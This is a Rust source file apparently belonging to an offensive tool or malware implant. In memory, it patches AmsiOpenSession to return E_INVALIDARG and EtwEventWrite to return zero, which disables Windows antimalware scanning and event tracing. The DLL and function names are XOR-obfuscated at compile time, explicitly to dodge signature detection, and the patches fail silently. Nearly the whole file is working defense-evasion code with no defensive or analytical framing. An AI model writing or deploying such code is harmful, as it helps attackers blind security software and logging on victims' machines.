// evasion.rs — AMSI + ETW in-process patching
//
// patch_amsi: patches AmsiOpenSession to return E_INVALIDARG (0x80070057).
//   No open session = AmsiScanBuffer cannot be called. Targets a less-
//   documented function than AmsiScanBuffer to avoid common signatures.
//   Strings are XOR-obfuscated at compile time so neither "amsi.dll" nor
//   "AmsiOpenSession" appear as plaintext in the binary.
//
// patch_etw: overwrites EtwEventWrite with xor eax,eax; ret.
//   EtwEventWrite string is also XOR-obfuscated.
//
// Both patches fail silently.

use windows::core::{Error, PCSTR};
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress, LoadLibraryA};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_EXECUTE_READWRITE, PAGE_PROTECTION_FLAGS};

// ── Compile-time string obfuscation ───────────────────────────────────────────

const KEY: u8 = 0x4E;

const fn obfuscate<const N: usize>(s: &[u8; N]) -> [u8; N] {
    let mut out = [0u8; N];
    let mut i = 0;
    while i < N {
        out[i] = s[i] ^ KEY;
        i += 1;
    }
    out
}

// "amsi.dll\0"
const OBF_AMSI_DLL: [u8; 9]       = obfuscate(b"amsi.dll\0");
// "AmsiOpenSession\0"
const OBF_AMSI_FN: [u8; 16]       = obfuscate(b"AmsiOpenSession\0");
// "ntdll.dll\0"
const OBF_NTDLL: [u8; 10]         = obfuscate(b"ntdll.dll\0");
// "EtwEventWrite\0"
const OBF_ETW_FN: [u8; 14]        = obfuscate(b"EtwEventWrite\0");

fn decode(enc: &[u8]) -> Vec<u8> {
    enc.iter().map(|&b| b ^ KEY).collect()
}

// ── Evasion entry point ────────────────────────────────────────────────────────

pub fn evade() {
    unsafe {
        let _ = patch_amsi();
        let _ = patch_etw();
    }
}

// ── AMSI: patch AmsiOpenSession → return E_INVALIDARG ─────────────────────────

unsafe fn patch_amsi() -> windows::core::Result<()> {
    // mov eax, E_INVALIDARG (0x80070057); ret
    let patch: [u8; 6] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3];

    let dll_name = decode(&OBF_AMSI_DLL);
    let fn_name  = decode(&OBF_AMSI_FN);

    let h_module = LoadLibraryA(PCSTR(dll_name.as_ptr()))?;
    let address  = GetProcAddress(h_module, PCSTR(fn_name.as_ptr()))
        .ok_or_else(Error::from_win32)? as *mut u8;

    let mut old = PAGE_PROTECTION_FLAGS(0);
    VirtualProtect(address.cast(), patch.len(), PAGE_EXECUTE_READWRITE, &mut old)?;
    std::ptr::copy_nonoverlapping(patch.as_ptr(), address, patch.len());
    VirtualProtect(address.cast(), patch.len(), old, &mut old)?;
    Ok(())
}

// ── ETW: patch EtwEventWrite → xor eax,eax; ret ───────────────────────────────

unsafe fn patch_etw() -> windows::core::Result<()> {
    let patch: [u8; 3] = [0x33, 0xC0, 0xC3];

    let dll_name = decode(&OBF_NTDLL);
    let fn_name  = decode(&OBF_ETW_FN);

    let h_module = GetModuleHandleA(PCSTR(dll_name.as_ptr()))?;
    let address  = GetProcAddress(h_module, PCSTR(fn_name.as_ptr()))
        .ok_or_else(Error::from_win32)? as *mut u8;

    let mut old = PAGE_PROTECTION_FLAGS(0);
    VirtualProtect(address.cast(), patch.len(), PAGE_EXECUTE_READWRITE, &mut old)?;
    std::ptr::copy_nonoverlapping(patch.as_ptr(), address, patch.len());
    VirtualProtect(address.cast(), patch.len(), old, &mut old)?;
    Ok(())
}
